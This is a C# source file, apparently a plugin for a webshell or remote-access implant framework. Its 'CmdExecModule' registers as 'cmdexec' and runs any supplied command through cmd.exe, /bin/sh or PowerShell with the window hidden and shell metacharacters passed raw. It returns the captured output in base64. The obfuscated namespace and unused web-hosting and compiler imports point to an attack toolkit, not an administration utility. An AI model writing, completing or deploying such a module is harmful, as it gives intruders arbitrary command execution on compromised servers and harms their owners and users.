using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Data;
using System.Data.Common;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO.Compression;
using System.Net.Sockets;
using System.Security.Principal;
using System.CodeDom.Compiler;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using System.Web;
using System.Web.Hosting;
using System.Web.Caching;
using System.Xml;
using Microsoft.CSharp;
using Microsoft.Win32;

namespace Kx7Qm
{
    public sealed class CmdExecModule
    {
        public object exec(IDictionary<string, object> args)
        {
            return Run(args);
        }

        public object cmd(IDictionary<string, object> args)
        {
            return Run(args);
        }

        private static object Run(IDictionary<string, object> args)
        {
            string command = Util.StrArg(args, new string[] { "command", "cmd" }, "");
            string program = Util.StrArg(args, new string[] { "program" }, "").Trim();
            bool windows = Environment.OSVersion.Platform == PlatformID.Win32NT;
            List<string> cmdLine = new List<string>();
            if (program.Length == 0)
            {
                if (windows)
                {
                    cmdLine.Add("cmd.exe");
                    cmdLine.Add("/c");
                }
                else
                {
                    cmdLine.Add("/bin/sh");
                    cmdLine.Add("-c");
                }
                cmdLine.Add(command);
            }
            else
            {
                string baseName = Path.GetFileName(program).ToLowerInvariant();
                if (baseName == "cmd" || baseName == "cmd.exe")
                {
                    cmdLine.Add(program);
                    cmdLine.Add("/d");
                    cmdLine.Add("/s");
                    cmdLine.Add("/c");
                    if (command.Length > 0) cmdLine.Add(command);
                }
                else if (baseName == "powershell" || baseName == "powershell.exe" || baseName == "pwsh" || baseName == "pwsh.exe")
                {
                    cmdLine.Add(program);
                    cmdLine.Add("-NoProfile");
                    cmdLine.Add("-Command");
                    cmdLine.Add(command);
                }
                else
                {
                    cmdLine.Add(program);
                    if (command.Length > 0) cmdLine.Add(command);
                }
            }
            string workdir = Util.StrArg(args, new string[] { "workdir", "cwd" }, "");
            int exitCode;
            byte[] outBytes;
            // cmd.exe /c with special chars (& | < > ^) needs raw command line; pass via Arguments directly.
            if (windows && (program.Length == 0 || Path.GetFileName(program).ToLowerInvariant() == "cmd" || Path.GetFileName(program).ToLowerInvariant() == "cmd.exe"))
            {
                outBytes = RunCmdRaw(cmdLine, command, program, workdir, out exitCode);
            }
            else
            {
                outBytes = Util.RunProcessCapture(cmdLine, workdir, 120000, out exitCode);
            }
            string text = Util.DecodeAuto(outBytes);
            Dictionary<string, object> d = new Dictionary<string, object>();
            d["success"] = true;
            d["exitCode"] = exitCode;
            d["stdout"] = text;
            d["outputBase64"] = Convert.ToBase64String(outBytes);
            d["outputBytes"] = Convert.ToBase64String(outBytes);
            d["program"] = cmdLine[0];
            d["command"] = command;
            d["workdir"] = workdir;
            return d;
        }

        private static byte[] RunCmdRaw(List<string> cmdLine, string command, string program, string workdir, out int exitCode)
        {
            string exe = cmdLine[0];
            List<string> rest = new List<string>();
            for (int i = 1; i < cmdLine.Count; i++) rest.Add(cmdLine[i]);
            ProcessStartInfo psi = new ProcessStartInfo();
            psi.FileName = exe;
            if (program.Length == 0)
            {
                // cmd.exe /c <command>: keep the raw command text (do not quote metacharacters).
                psi.Arguments = "/c " + command;
            }
            else
            {
                psi.Arguments = "/d /s /c \"" + command + "\"";
            }
            psi.UseShellExecute = false;
            psi.CreateNoWindow = true;
            psi.RedirectStandardOutput = true;
            psi.RedirectStandardError = true;
            psi.RedirectStandardInput = true;
            if (!string.IsNullOrEmpty(workdir) && Directory.Exists(workdir)) psi.WorkingDirectory = workdir;
            Process p = Process.Start(psi);
            MemoryStream ms = new MemoryStream();
            object gate = new object();
            Thread t1 = new Thread(delegate() { Pump(p.StandardOutput.BaseStream, ms, gate); });
            Thread t2 = new Thread(delegate() { Pump(p.StandardError.BaseStream, ms, gate); });
            t1.IsBackground = true;
            t2.IsBackground = true;
            t1.Start();
            t2.Start();
            try { p.StandardInput.Close(); } catch (Exception) { }
            p.WaitForExit(120000);
            t1.Join(3000);
            t2.Join(3000);
            try { exitCode = p.ExitCode; } catch (Exception) { exitCode = -1; }
            try { p.Dispose(); } catch (Exception) { }
            lock (gate) { return ms.ToArray(); }
        }

        private static void Pump(Stream src, MemoryStream dst, object gate)
        {
            try
            {
                byte[] buf = new byte[4096];
                int n;
                while ((n = src.Read(buf, 0, buf.Length)) > 0)
                {
                    lock (gate) { dst.Write(buf, 0, n); }
                }
            }
            catch (Exception)
            {
            }
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("cmdexec", new CmdExecModule());
        }
    }
}
